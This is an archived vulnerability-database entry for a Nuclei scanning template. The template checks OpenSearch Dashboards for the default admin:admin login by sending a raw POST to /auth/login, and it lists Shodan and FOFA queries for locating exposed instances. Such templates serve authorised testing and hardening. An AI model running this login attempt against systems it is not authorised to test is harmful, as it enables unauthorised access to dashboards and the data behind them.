---
title: 'opensearch-dashboard-default-login: OpenSearch Dashboard - Default Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: OpenSearch Dashboard
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/opensearch-default-login.yaml
biupoc_url: https://poc.biu.life/ti/LCM6WL0IZmw_jG1RTglzkWoTqEMqt2SrCpNhI0oX-p2yiBynD1VugNs6bVnssAnCF2Rjb9vSLRdc1hUFYMjFpAl3OnfKx3EIczx-3CRPfG8
references:
- https://forum.opensearch.org/t/what-are-the-correct-default-username-and-password-for-opensearch-dashboards/8970
- https://forum.opensearch.org/t/default-password-for-opensearch-dashboard-with-opensearch-cluster-deployed-using-aws-opensearch-service/16649
- https://github.com/opensearch-project/security/issues/4068
- https://opensearch.org/blog/replacing-default-admin-credentials/
- https://docs.escape.tech/documentation/platform/vulnerabilities/opensearch_dashboard_default_login/
- https://www.ibm.com/docs/en/devops-plan/3.0.6?topic=chart-updating-opensearch-opensearch-dashboards-password
- https://forum.opensearch.org/t/opensearch-dashboards-initial-password-docs-update-2-12/20119
- https://code.dblock.org/2023/08/08/changing-the-default-admin-password-in-opensearch.html
- https://forum.opensearch.org/t/trouble-logging-into-opensearch-dashboards-for-the-first-time-with-default-credentials/10926
- https://docs.opensearch.org/latest/security/getting-started/
- https://pentest-tools.com/vulnerabilities-exploits/opensearch-dashboard-default-login_27296
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/opensearch-default-login.yaml
- https://opster.com/guides/opensearch/opensearch-security/opensearch-default-username-and-password/
---

# opensearch-dashboard-default-login: OpenSearch Dashboard - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/LCM6WL0IZmw_jG1RTglzkWoTqEMqt2SrCpNhI0oX-p2yiBynD1VugNs6bVnssAnCF2Rjb9vSLRdc1hUFYMjFpAl3OnfKx3EIczx-3CRPfG8) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：OpenSearch Dashboard
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

OpenSearch Dashboard is a community-driven, open source search and analytics suite. This template detects instances using default credentials (admin:admin).

## PoC

```yaml
id: opensearch-dashboard-default-login

info:
  name: OpenSearch Dashboard - Default Login
  author: ritikchaddha
  severity: high
  description: |
    OpenSearch Dashboard is a community-driven, open source search and analytics suite. This template detects instances using default credentials (admin:admin).
  reference:
    - https://opensearch.org/docs/latest/security/access-control/users-roles/
    - https://github.com/opensearch-project/OpenSearch-Dashboards
  metadata:
    verified: true
    max-request: 1
    shodan-query: title:"OpenSearch"
    fofa-query: title="OpenSearch"
  tags: opensearch,default-login,misconfig,vuln

variables:
  username: admin
  password: admin

http:
  - raw:
      - |
        POST /auth/login HTTP/1.1
        Host: {{Hostname}}
        osd-xsrf: osd-fetch
        Content-Type: application/json

        {"username":"{{username}}","password":"{{password}}"}

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains_all(body, "username\":", "roles\":")'
          - 'contains(content_type, "application/json")'
        condition: and
# digest: 4a0a00473045022008ef4d5f2dadfb63c16a8c38c5da1dd646d56e9c2c42888e917ffbb2b03b089d0221009fdf7532c722b8e49b77f3eea64b6101ffeb795a2d0b5ed11ababea3c6c09769:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_opensearch-dashboard-default-login-opensearch-dashboard-default-login.yaml`](../../pocs/2025/2025_opensearch-dashboard-default-login-opensearch-dashboard-default-login.yaml)


## 参考链接

- https://forum.opensearch.org/t/what-are-the-correct-default-username-and-password-for-opensearch-dashboards/8970
- https://forum.opensearch.org/t/default-password-for-opensearch-dashboard-with-opensearch-cluster-deployed-using-aws-opensearch-service/16649
- https://github.com/opensearch-project/security/issues/4068
- https://opensearch.org/blog/replacing-default-admin-credentials/
- https://docs.escape.tech/documentation/platform/vulnerabilities/opensearch_dashboard_default_login/
- https://www.ibm.com/docs/en/devops-plan/3.0.6?topic=chart-updating-opensearch-opensearch-dashboards-password
- https://forum.opensearch.org/t/opensearch-dashboards-initial-password-docs-update-2-12/20119
- https://code.dblock.org/2023/08/08/changing-the-default-admin-password-in-opensearch.html
- https://forum.opensearch.org/t/trouble-logging-into-opensearch-dashboards-for-the-first-time-with-default-credentials/10926
- https://docs.opensearch.org/latest/security/getting-started/
- https://pentest-tools.com/vulnerabilities-exploits/opensearch-dashboard-default-login_27296
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/opensearch-default-login.yaml
- https://opster.com/guides/opensearch/opensearch-security/opensearch-default-username-and-password/
